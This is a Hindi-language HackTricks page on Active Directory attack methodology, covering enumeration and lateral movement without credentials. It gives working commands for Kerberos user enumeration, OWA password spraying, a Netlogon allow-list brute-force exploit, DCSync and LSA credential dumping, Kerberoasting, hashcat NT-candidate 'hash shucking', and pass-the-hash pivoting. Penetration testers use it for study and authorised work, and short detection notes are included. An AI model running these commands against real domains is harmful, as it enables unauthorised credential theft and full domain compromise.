# <span class="translation-source-anchor" id="active-directory-methodology"></span>एक्टिव डायरेक्टरी की कार्यप्रणाली

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>मूल परिचय

**एक्टिव डायरेक्टरी** एक बुनियादी तकनीक है, जो **नेटवर्क प्रशासकों** को नेटवर्क के भीतर **डोमेन**, **उपयोगकर्ताओं** और **ऑब्जेक्ट** कुशलतापूर्वक बनाने और प्रबंधित करने में सक्षम बनाती है। इसे बड़े पैमाने पर उपयोग के लिए बनाया गया है, जिससे बड़ी संख्या में उपयोगकर्ताओं को प्रबंधनीय **समूहों** और **उपसमूहों** में व्यवस्थित किया जा सकता है, जबकि विभिन्न स्तरों पर **एक्सेस अधिकारों** को नियंत्रित किया जाता है।

**एक्टिव डायरेक्टरी** की संरचना तीन मुख्य स्तरों से बनी है: **डोमेन**, **ट्री** और **फ़ॉरेस्ट**। एक **डोमेन** में ऑब्जेक्ट का एक समूह होता है, जैसे **उपयोगकर्ता** या **डिवाइस**, जो एक साझा डेटाबेस का उपयोग करते हैं। **ट्री** ऐसे डोमेन के समूह होते हैं, जो एक साझा संरचना से जुड़े होते हैं, और **फ़ॉरेस्ट** कई ट्री का संग्रह होता है, जो **विश्वास संबंधों** के ज़रिए आपस में जुड़े होते हैं और संगठनात्मक संरचना का सर्वोच्च स्तर बनाते हैं। इनमें से प्रत्येक स्तर पर विशिष्ट **एक्सेस** और **संचार अधिकार** निर्धारित किए जा सकते हैं।

**एक्टिव डायरेक्टरी** की प्रमुख अवधारणाओं में शामिल हैं:

1. **डायरेक्टरी** – एक्टिव डायरेक्टरी ऑब्जेक्ट से संबंधित सभी जानकारी रखती है।
2. **ऑब्जेक्ट** – डायरेक्टरी में मौजूद इकाइयों को दर्शाता है, जिनमें **उपयोगकर्ता**, **समूह** या **साझा फ़ोल्डर** शामिल हैं।
3. **डोमेन** – डायरेक्टरी ऑब्जेक्ट के लिए एक कंटेनर का काम करता है। एक **फ़ॉरेस्ट** में कई डोमेन हो सकते हैं, जिनमें से प्रत्येक अपने ऑब्जेक्ट का संग्रह बनाए रखता है।
4. **ट्री** – उन डोमेन का समूह जिनका मूल डोमेन एक ही होता है।
5. **फ़ॉरेस्ट** – एक्टिव डायरेक्टरी की संगठनात्मक संरचना का सर्वोच्च स्तर, जिसमें कई ट्री होते हैं और उनके बीच **विश्वास संबंध** होते हैं।

**एक्टिव डायरेक्टरी डोमेन सर्विसेज़ (AD DS)** में नेटवर्क के भीतर केंद्रीय प्रबंधन और संचार के लिए ज़रूरी कई सेवाएँ शामिल हैं। इनमें शामिल हैं:

1. **डोमेन सर्विसेज़** – डेटा संग्रहण को केंद्रीकृत करती हैं और **उपयोगकर्ताओं** तथा **डोमेन** के बीच होने वाली गतिविधियों का प्रबंधन करती हैं, जिनमें **प्रमाणीकरण** और **खोज** की सुविधाएँ शामिल हैं।
2. **सर्टिफ़िकेट सर्विसेज़** – सुरक्षित **डिजिटल प्रमाणपत्रों** के निर्माण, वितरण और प्रबंधन की देखरेख करती हैं।
3. **लाइटवेट डायरेक्टरी सर्विसेज़** – **LDAP प्रोटोकॉल** के माध्यम से डायरेक्टरी-सक्षम एप्लिकेशन को सहायता देती हैं।
4. **डायरेक्टरी फ़ेडरेशन सर्विसेज़** – एक ही सत्र में कई वेब एप्लिकेशन पर उपयोगकर्ताओं को प्रमाणित करने के लिए **एकल साइन-ऑन** की सुविधा देती हैं।
5. **राइट्स मैनेजमेंट** – कॉपीराइट-सुरक्षित सामग्री के अनधिकृत वितरण और उपयोग को नियंत्रित करके उसकी सुरक्षा में मदद करता है।
6. **DNS सेवा** – **डोमेन नामों** के रिज़ॉल्यूशन के लिए अत्यंत महत्वपूर्ण है।

अधिक विस्तृत जानकारी के लिए देखें: [**TechTerms - एक्टिव डायरेक्टरी की परिभाषा**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**केर्बरोस प्रमाणीकरण**

AD पर **हमला करना** सीखने के लिए, आपको **Kerberos प्रमाणीकरण प्रक्रिया** को अच्छी तरह **समझना** होगा।\
[**अगर आपको अब भी नहीं पता कि यह कैसे काम करता है, तो यह पेज पढ़ें।**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>चीट शीट

आप [https://wadcoms.github.io/](https://wadcoms.github.io) पर बहुत कुछ ले सकते हैं, ताकि AD की गणना/शोषण के लिए चलाए जा सकने वाले कमांडों पर एक त्वरित नज़र डाल सकें।

> [!WARNING]
> Kerberos संचार के लिए आम तौर पर **पूरी तरह योग्य डोमेन नाम (FQDN)** की आवश्यकता होती है, ताकि क्लाइंट सही SPN के लिए टिकट प्राप्त कर सके। IP पते से किसी मशीन तक पहुँचने पर अक्सर Kerberos के बजाय NTLM का उपयोग होता है।

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Active Directory की जाँच (कोई क्रेडेंशियल/सेशन नहीं)

अगर आपको किसी AD परिवेश तक पहुँच मिली है, लेकिन आपके पास कोई क्रेडेंशियल/सेशन नहीं है, तो आप:

- **नेटवर्क का पेनटेस्ट करें:**
  - नेटवर्क स्कैन करें, मशीनें और खुले पोर्ट खोजें, और उनमें **कमज़ोरियों का शोषण** करने या उनसे **क्रेडेंशियल निकालने** की कोशिश करें (उदाहरण के लिए, [प्रिंटर बहुत दिलचस्प लक्ष्य हो सकते हैं](ad-information-in-printers.md))।
  - DNS की गणना करने से डोमेन के प्रमुख सर्वरों, जैसे वेब, प्रिंटर, शेयर, VPN, मीडिया आदि के बारे में जानकारी मिल सकती है।
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - यह कैसे करना है, इस बारे में अधिक जानकारी के लिए सामान्य [**पेनटेस्टिंग पद्धति**](../../generic-methodologies-and-resources/pentesting-methodology.md) देखें।
- **SMB सेवाओं पर null और Guest पहुँच की जाँच करें** (यह आधुनिक Windows संस्करणों पर काम नहीं करेगा):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - SMB सर्वर की गणना कैसे करें, इस बारे में अधिक विस्तृत मार्गदर्शिका यहाँ मिल सकती है:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **LDAP की गणना करें**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - LDAP की गणना कैसे करें, इस बारे में अधिक विस्तृत मार्गदर्शिका यहाँ मिल सकती है (**अनाम पहुँच पर विशेष ध्यान दें**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **नेटवर्क को पॉइज़न करें**
  - [**Responder के साथ सेवाओं का रूप धारण करके**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) क्रेडेंशियल जुटाएँ
  - [**रिले हमले का दुरुपयोग करके**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) होस्ट तक पहुँचें
  - **evil-S** के साथ [**नकली UPnP सेवाएँ**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856) उजागर करके क्रेडेंशियल जुटाएँ
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - डोमेन परिवेश के अंदर मौजूद आंतरिक दस्तावेज़ों, सोशल मीडिया और सेवाओं (मुख्यतः वेब) से, साथ ही सार्वजनिक रूप से उपलब्ध स्रोतों से उपयोगकर्ता नाम/नाम निकालें।
  - अगर आपको कंपनी के कर्मचारियों के पूरे नाम मिलें, तो आप AD के अलग-अलग **उपयोगकर्ता नाम प्रारूप (**[**यह पढ़ें**](https://activedirectorypro.com/active-directory-user-naming-convention/)) आज़मा सकते हैं। सबसे आम प्रारूप हैं: _नामउपनाम_, _नाम.उपनाम_, _नामउप_ (दोनों के 3 अक्षर), _नाम.उप_, _नाम का पहला अक्षर और उपनाम_, _नाम का पहला अक्षर.उपनाम_, _उपनामनाम_, _उपनाम.नाम_, _उपनाम और नाम का पहला अक्षर_, _उपनाम.नाम का पहला अक्षर_, 3 _यादृच्छिक अक्षर और 3 यादृच्छिक अंक_ (abc123)।
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>उपयोगकर्ता गणना

- **अनाम SMB/LDAP गणना:** [**SMB पेनटेस्टिंग**](../../network-services-pentesting/pentesting-smb/index.html) और [**LDAP पेनटेस्टिंग**](../../network-services-pentesting/pentesting-ldap.md) पेज देखें।
- **Kerbrute गणना**: जब **अमान्य उपयोगकर्ता नाम का अनुरोध किया जाता है** , तो सर्वर **Kerberos त्रुटि** कोड _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_ के साथ जवाब देता है, जिससे हम पता लगा सकते हैं कि उपयोगकर्ता नाम अमान्य था। **मान्य उपयोगकर्ता नाम** पर **AS-REP प्रतिक्रिया में TGT** मिल सकता है या त्रुटि _KRB5KDC_ERR_PREAUTH_REQUIRED_ मिल सकती है, जिसका अर्थ है कि उपयोगकर्ता को पूर्व-प्रमाणीकरण करना आवश्यक है।
- **MS-NRPC के विरुद्ध कोई प्रमाणीकरण नहीं**: डोमेन नियंत्रकों पर MS-NRPC (Netlogon) इंटरफ़ेस के विरुद्ध auth-level = 1 (कोई प्रमाणीकरण नहीं) का उपयोग करना। यह विधि बिना किसी क्रेडेंशियल के यह जाँचने के लिए कि उपयोगकर्ता या कंप्यूटर मौजूद है या नहीं, MS-NRPC इंटरफ़ेस से बाइंड होने के बाद `DsrGetDcNameEx2` फ़ंक्शन को कॉल करती है। [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) टूल इस तरह की गणना लागू करता है। यह शोध [यहाँ](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf) उपलब्ध है<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA (Outlook Web Access) सर्वर**

अगर आपको नेटवर्क में इनमें से कोई सर्वर मिला है, तो आप उसके विरुद्ध **उपयोगकर्ता गणना भी कर सकते हैं**। उदाहरण के लिए, आप [**MailSniper**](https://github.com/dafthack/MailSniper) टूल का इस्तेमाल कर सकते हैं:

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> आपको उपयोगकर्ता नामों की सूचियाँ [**इस GitHub रिपॉज़िटरी**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) और इस अन्य रिपॉज़िटरी ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)) में मिल सकती हैं।
>
> हालाँकि, इस चरण से पहले की गई रिकॉन प्रक्रिया से आपके पास **कंपनी में काम करने वाले लोगों के नाम** होने चाहिए। उनके नाम और उपनाम का उपयोग करके, आप संभावित मान्य उपयोगकर्ता नाम बनाने के लिए [**namemash.py**](https://gist.github.com/superkojiman/11076951) स्क्रिप्ट इस्तेमाल कर सकते हैं।

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Netlogon के कमज़ोर चैनल की अनुमति-सूची का दुरुपयोग (Onelogon)

DC पर **Zerologon** पैच किए जाने के बाद भी, स्पष्ट रूप से अनुमति-सूची में शामिल खाते **पुराने/कमज़ोर Netlogon सुरक्षित-चैनल व्यवहार** के कारण जोखिम में रह सकते हैं। जोखिमपूर्ण कॉन्फ़िगरेशन GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** या उससे मेल खाने वाला रजिस्ट्री मान **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`** है।

यह मान एक **SDDL सुरक्षा डिस्क्रिप्टर** है (देखें [सुरक्षा डिस्क्रिप्टर](security-descriptors.md))। DACL में संबंधित ACE की अनुमति पाने वाले किसी भी खाते या समूह को निशाना बनाया जा सकता है। उदाहरण के लिए, `O:BAG:BAD:(A;;RC;;;WD)` प्रभावी रूप से **सभी को** अनुमति-सूची में शामिल करता है।

ऑपरेटर के लिए व्यावहारिक कार्यप्रवाह:

1. **अनुमति-सूची में शामिल प्रिंसिपल पहचानें**—**SYSVOL/GPO** और **सक्रिय DC रजिस्ट्री**, दोनों की जाँच करें।
2. SDDL में मिले **SID को वास्तविक AD उपयोगकर्ताओं/कंप्यूटरों से जोड़ें** और **DC मशीन खातों**, **ट्रस्ट खातों** तथा अन्य विशेषाधिकार प्राप्त मशीनों को प्राथमिकता दें।
3. अनुमति-सूची में शामिल खाते के रूप में बार-बार **MS-NRPC / Netlogon प्रमाणीकरण** का प्रयास करें।
4. सफल अनुमान के बाद, लक्ष्य खाते का पासवर्ड रीसेट करने के लिए **Netlogon पासवर्ड-सेटिंग** का दुरुपयोग करें (सार्वजनिक PoC इसे खाली स्ट्रिंग पर सेट करता है)।<sup>[[9]](#references)[[10]](#references)</sup>

सार्वजनिक आर्टिफ़ैक्ट से त्वरित ट्रायेज / लैब उदाहरण:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **स्कैनर** उपयोगी है, क्योंकि प्रभावी अनुमति-सूची **SYSVOL**, **रजिस्ट्री**, या दोनों में हो सकती है।
- एक बार संवेदनशील खाते की पहचान हो जाने पर, एक्सप्लॉइट का रास्ता अपने आप में महत्वपूर्ण है, क्योंकि इसके लिए **Domain Admin विशेषाधिकारों की आवश्यकता नहीं होती**।
- `DC$` जैसे **डोमेन कंट्रोलर मशीन खाते** पर नियंत्रण पाना विशेष रूप से खतरनाक है, क्योंकि उसका पासवर्ड रीसेट करने से सीधे **AD पर नियंत्रण पाने** के व्यापक रास्ते खुल सकते हैं।
- **ब्रूट-फोर्स की व्यवहार्यता** मोड पर निर्भर करती है: सार्वजनिक आर्टिफैक्ट में मीट-इन-द-मिडल तरीका, जब कोई अन्य कंप्यूटर खाता उपलब्ध हो तो **24-बिट** ब्रूट फोर्स, और धीमे **32-बिट** विकल्प बताए गए हैं।

पता लगाने / सुरक्षा मज़बूत करने संबंधी नोट:

- अनुमति-सूची नीति का ऑडिट करें और अस्थायी, स्पष्ट रूप से आवश्यक संगतता अपवादों के अलावा बाकी सभी चीज़ें हटा दें।
- DC के **System** इवेंट **5827/5828/5829/5830/5831** पर नज़र रखें, ताकि पता चले कि असुरक्षित Netlogon कनेक्शनों को नीति के तहत अस्वीकार किया जा रहा है, खोजा जा रहा है या स्पष्ट रूप से अनुमति दी जा रही है।
- `VulnerableChannelAllowList` में मौजूद खातों को **उच्च जोखिम वाला** मानें, जब तक पुरानी निर्भरता को हटा नहीं दिया जाता।

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>एक या कई उपयोगकर्ता नाम जानना

ठीक है, तो आपको पता है कि आपके पास पहले से एक मान्य उपयोगकर्ता नाम है, लेकिन पासवर्ड नहीं... फिर यह आज़माएँ:

- [**ASREPRoast**](asreproast.md): यदि किसी उपयोगकर्ता के पास _DONT_REQ_PREAUTH_ विशेषता **नहीं है** , तो आप उस उपयोगकर्ता के लिए **AS_REP संदेश का अनुरोध कर सकते हैं** , जिसमें उपयोगकर्ता के पासवर्ड से प्राप्त कुंजी द्वारा एन्क्रिप्ट किया गया कुछ डेटा होगा।
- [**पासवर्ड स्प्रेइंग**](password-spraying.md): आइए, खोजे गए हर उपयोगकर्ता के लिए सबसे **आम पासवर्ड** आज़माएँ; हो सकता है कि कोई उपयोगकर्ता कमज़ोर पासवर्ड इस्तेमाल कर रहा हो (पासवर्ड नीति! ध्यान में रखें)।
  - ध्यान दें कि उपयोगकर्ताओं के मेल सर्वर तक पहुँच पाने की कोशिश के लिए आप **OWA सर्वरों पर भी स्प्रे कर सकते हैं**।


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NS पॉइज़निंग

आप नेटवर्क के कुछ प्रोटोकॉल को **पॉइज़न** करके क्रैक करने के लिए कुछ चुनौती **हैश** **प्राप्त** कर सकते हैं: **नेटवर्क**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM रिले

Active Directory की गणना से उपयोगकर्ता नाम, ईमेल पहचानकर्ता और नामकरण पैटर्न, संभावित होस्ट तथा ऐसी सेवाओं का पता चलता है जिन्हें प्रमाणीकरण के लिए विवश किया जा सकता है। इस जानकारी का उपयोग व्यवहार्य NTLM [**रिले हमलों**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) और AD परिवेश में प्रवेश के संभावित रास्तों की पहचान करने के लिए करें।

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExec वर्कस्पेस-आधारित खोज और रिले स्थिति जाँच

- हर एंगेजमेंट के लिए AD खोज की स्थिति अलग रखने हेतु **`nxcdb` वर्कस्पेस** इस्तेमाल करें: `workspace create <name>` हर प्रोटोकॉल के लिए `~/.nxc/workspaces/<name>` के अंतर्गत SQLite डेटाबेस बनाता है (smb/mssql/winrm/ldap आदि)। `proto smb|mssql|winrm` से दृश्य बदलें और इकट्ठे किए गए रहस्यों की सूची `creds` से देखें। काम पूरा होने पर संवेदनशील डेटा को मैन्युअल रूप से मिटाएँ: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- **`netexec smb <cidr>`** से सबनेट की त्वरित खोज में **डोमेन**, **OS बिल्ड**, **SMB साइनिंग आवश्यकताएँ** और **Null Auth** सामने आते हैं। `(signing:False)` दिखाने वाले सदस्य **रिले हमलों के प्रति संवेदनशील** होते हैं, जबकि DC में अक्सर साइनिंग आवश्यक होती है।
- लक्ष्य निर्धारण आसान करने के लिए NetExec आउटपुट से सीधे **/etc/hosts में होस्टनाम** जनरेट करें:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- जब साइनिंग के कारण **DC पर SMB रिले अवरुद्ध हो** , तब भी **LDAP** की स्थिति जाँचें: `netexec ldap <dc>` `(signing:None)` / कमज़ोर चैनल बाइंडिंग को दर्शाता है। जिस DC पर SMB साइनिंग आवश्यक है, लेकिन LDAP साइनिंग अक्षम है, वह अब भी **LDAP पर रिले** करने का एक व्यवहार्य लक्ष्य है—जैसे **SPN-रहित RBCD** के दुरुपयोग के लिए।

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>क्लाइंट-साइड प्रिंटर क्रेडेंशियल लीक → डोमेन क्रेडेंशियल का थोक सत्यापन

- प्रिंटर/वेब UI कभी-कभी **HTML में छिपे हुए एडमिन पासवर्ड एम्बेड करते हैं**। सोर्स/डेवटूल देखने पर पासवर्ड का स्पष्ट टेक्स्ट दिख सकता है (उदा., `<input value="<password>">`), जिससे स्कैन/प्रिंट रिपॉज़िटरी तक Basic-auth पहुँच मिलती है।
- प्राप्त प्रिंट जॉब में प्रति-उपयोगकर्ता पासवर्ड वाले **सादे टेक्स्ट के ऑनबोर्डिंग दस्तावेज़** हो सकते हैं। परीक्षण के दौरान जोड़ियों को संरेखित रखें:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>NTLM क्रेडेंशियल चुराएँ

यदि आप **अन्य PC या शेयरों तक पहुँच सकते हैं** और आपके पास **null या guest उपयोगकर्ता** है, तो आप **फ़ाइलें रख** सकते हैं (जैसे SCF फ़ाइल), जिन्हें किसी तरह एक्सेस करने पर आपके विरुद्ध NTLM प्रमाणीकरण t**rigger होगा** , ताकि आप उसे क्रैक करने के लिए **NTLM चैलेंज** **चुरा** सकें:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Hash Shucking और NT-Candidate हमले

**Hash shucking** आपके पास पहले से मौजूद हर NT हैश को दूसरे, धीमे फ़ॉर्मैट के लिए संभावित पासवर्ड मानता है, जिनकी कुंजी सामग्री सीधे NT हैश से निकाली जाती है। Kerberos RC4 टिकट, NetNTLM चैलेंज या कैश किए गए क्रेडेंशियल के लंबे पासफ़्रेज़ को ब्रूट-फ़ोर्स करने के बजाय, NT हैश को Hashcat के NT-candidate मोड में डालें और उसे पासवर्ड के पुनः उपयोग की पुष्टि करने दें—बिना कभी सादा टेक्स्ट जाने। यह विशेष रूप से डोमेन पर नियंत्रण हासिल करने के बाद कारगर है, जब आप हज़ारों मौजूदा और पुराने NT हैश जुटा सकते हैं।<sup>[[5]](#references)</sup>

Shucking का उपयोग करें, जब:

- आपके पास DCSync, SAM/SECURITY डंप या क्रेडेंशियल वॉल्ट से प्राप्त NT हैशों का संग्रह हो और दूसरे डोमेन/फ़ॉरेस्ट में पुनः उपयोग की जाँच करनी हो।
- आप RC4-आधारित Kerberos सामग्री (`$krb5tgs$23$`, `$krb5asrep$23$`), NetNTLM प्रतिक्रियाएँ या DCC/DCC2 ब्लॉब कैप्चर करते हैं।
- आप लंबे, क्रैक न किए जा सकने वाले पासफ़्रेज़ के पुनः उपयोग को तेज़ी से साबित करना चाहते हैं और तुरंत Pass-the-Hash के ज़रिए आगे बढ़ना चाहते हैं।

यह तकनीक उन एन्क्रिप्शन प्रकारों पर **काम नहीं करती** जिनकी कुंजियाँ NT हैश नहीं होतीं (जैसे Kerberos etype 17/18 AES)। यदि डोमेन में केवल AES अनिवार्य है, तो आपको सामान्य पासवर्ड मोड पर लौटना होगा।

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>NT हैश का संग्रह तैयार करना

- **DCSync/NTDS** – अधिकतम संभव NT हैश (और उनके पिछले मान) प्राप्त करने के लिए हिस्ट्री विकल्प के साथ `secretsdump.py` का उपयोग करें:

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  हिस्ट्री प्रविष्टियाँ संभावित उम्मीदवारों का दायरा काफ़ी बढ़ा देती हैं, क्योंकि Microsoft प्रत्येक खाते के अधिकतम 24 पिछले हैश रख सकता है। NTDS सीक्रेट प्राप्त करने के और तरीकों के लिए देखें:

{{#ref}}
dcsync.md
{{#endref}}

- **एंडपॉइंट कैश डंप** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (या Mimikatz `lsadump::sam /patch`) स्थानीय SAM/SECURITY डेटा और कैश किए गए डोमेन लॉगऑन (DCC/DCC2) निकालता है। डुप्लिकेट हटाएँ और उन हैशों को उसी `nt_candidates.txt` सूची में जोड़ें।
- **मेटाडेटा ट्रैक करें** – हर हैश से जुड़े उपयोगकर्ता नाम/डोमेन को संभालकर रखें (भले ही वर्डलिस्ट में केवल हेक्स हो)। मिलते हुए हैश तुरंत बताते हैं कि Hashcat के विजयी उम्मीदवार दिखाने पर कौन-सा प्रिंसिपल पासवर्ड दोहरा रहा है।
- उसी फ़ॉरेस्ट या किसी विश्वसनीय फ़ॉरेस्ट के उम्मीदवारों को प्राथमिकता दें; इससे shucking के दौरान मेल मिलने की संभावना अधिकतम होती है।

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat NT-कैंडिडेट मोड

| हैश प्रकार                                | पासवर्ड मोड | NT-कैंडिडेट मोड |
| ---------------------------------------- | ------------- | ----------------- |
| डोमेन कैश्ड क्रेडेंशियल (DCC)          | 1100          | 31500             |
| डोमेन कैश्ड क्रेडेंशियल 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ प्री-ऑथ      | 7500          | _N/A_             |
| Kerberos 5 एन्क्रिप्शन प्रकार 23 TGS-REP (Kerberoast हमला) | 13100         | 35300             |
| Kerberos 5 एन्क्रिप्शन प्रकार 23 AS-REP               | 18200         | 35400             |

Notes:

- NT-कैंडिडेट इनपुट **असंसाधित 32-हेक्स NT हैश ही रहने चाहिए**। नियम इंजन बंद रखें (न `-r`, न हाइब्रिड मोड), क्योंकि मैनिपुलेशन से कैंडिडेट की-मटीरियल दूषित हो जाता है।
- ये मोड स्वाभाविक रूप से तेज़ नहीं हैं, लेकिन NTLM कीस्पेस (~30,000 MH/s on an M3 Max) Kerberos RC4 (~300 MH/s) से ~100× तेज़ है। पूरे धीमे फ़ॉर्मैट में पासवर्ड स्पेस तलाशने की तुलना में चुनी हुई NT सूची की जाँच करना कहीं सस्ता है।
- हमेशा **Hashcat का नवीनतम बिल्ड** चलाएँ (`git clone https://github.com/hashcat/hashcat && make install`), क्योंकि मोड 31500/31600/35300/35400 हाल ही में जारी हुए हैं।<sup>[[7]](#references)</sup>
- फ़िलहाल AS-REQ Pre-Auth के लिए कोई NT मोड नहीं है, और AES etype (19600/19700) के लिए प्लेनटेक्स्ट पासवर्ड आवश्यक है, क्योंकि उनकी कीज़ PBKDF2 के ज़रिए UTF-16LE पासवर्ड से प्राप्त होती हैं, कच्चे NT हैश से नहीं।

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>उदाहरण – Kerberoast RC4 (मोड 35300)

1. कम विशेषाधिकार वाले उपयोगकर्ता से लक्षित SPN के लिए RC4 TGS कैप्चर करें (विवरण के लिए Kerberoast पेज देखें):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. अपनी NT सूची से टिकट शुक करें:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat हर NT कैंडिडेट से RC4 की निकालता है और `$krb5tgs$23$...` ब्लॉब को सत्यापित करता है। मेल मिलने पर पुष्टि होती है कि सर्विस अकाउंट आपके मौजूदा NT हैश में से किसी एक का उपयोग करता है।

3. तुरंत PtH के ज़रिए पिवट करें:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   ज़रूरत पड़ने पर आप बाद में `hashcat -m 1000 <matched_hash> wordlists/` से प्लेनटेक्स्ट वापस पा सकते हैं।

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>उदाहरण – कैश्ड क्रेडेंशियल (मोड 31600)

1. कम्प्रोमाइज़ किए गए वर्कस्टेशन से कैश्ड लॉगिन डंप करें:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. दिलचस्प डोमेन उपयोगकर्ता की DCC2 लाइन को `dcc2_highpriv.txt` में कॉपी करें और उसे शुक करें:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. एक सफल मिलान से आपकी सूची में पहले से ज्ञात NT हैश मिलता है, जिससे साबित होता है कि कैश किया गया उपयोगकर्ता पासवर्ड का फिर से उपयोग कर रहा है। इसे सीधे PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) के लिए इस्तेमाल करें या स्ट्रिंग पुनर्प्राप्त करने के लिए तेज़ NTLM मोड में ब्रूट-फ़ोर्स करें।

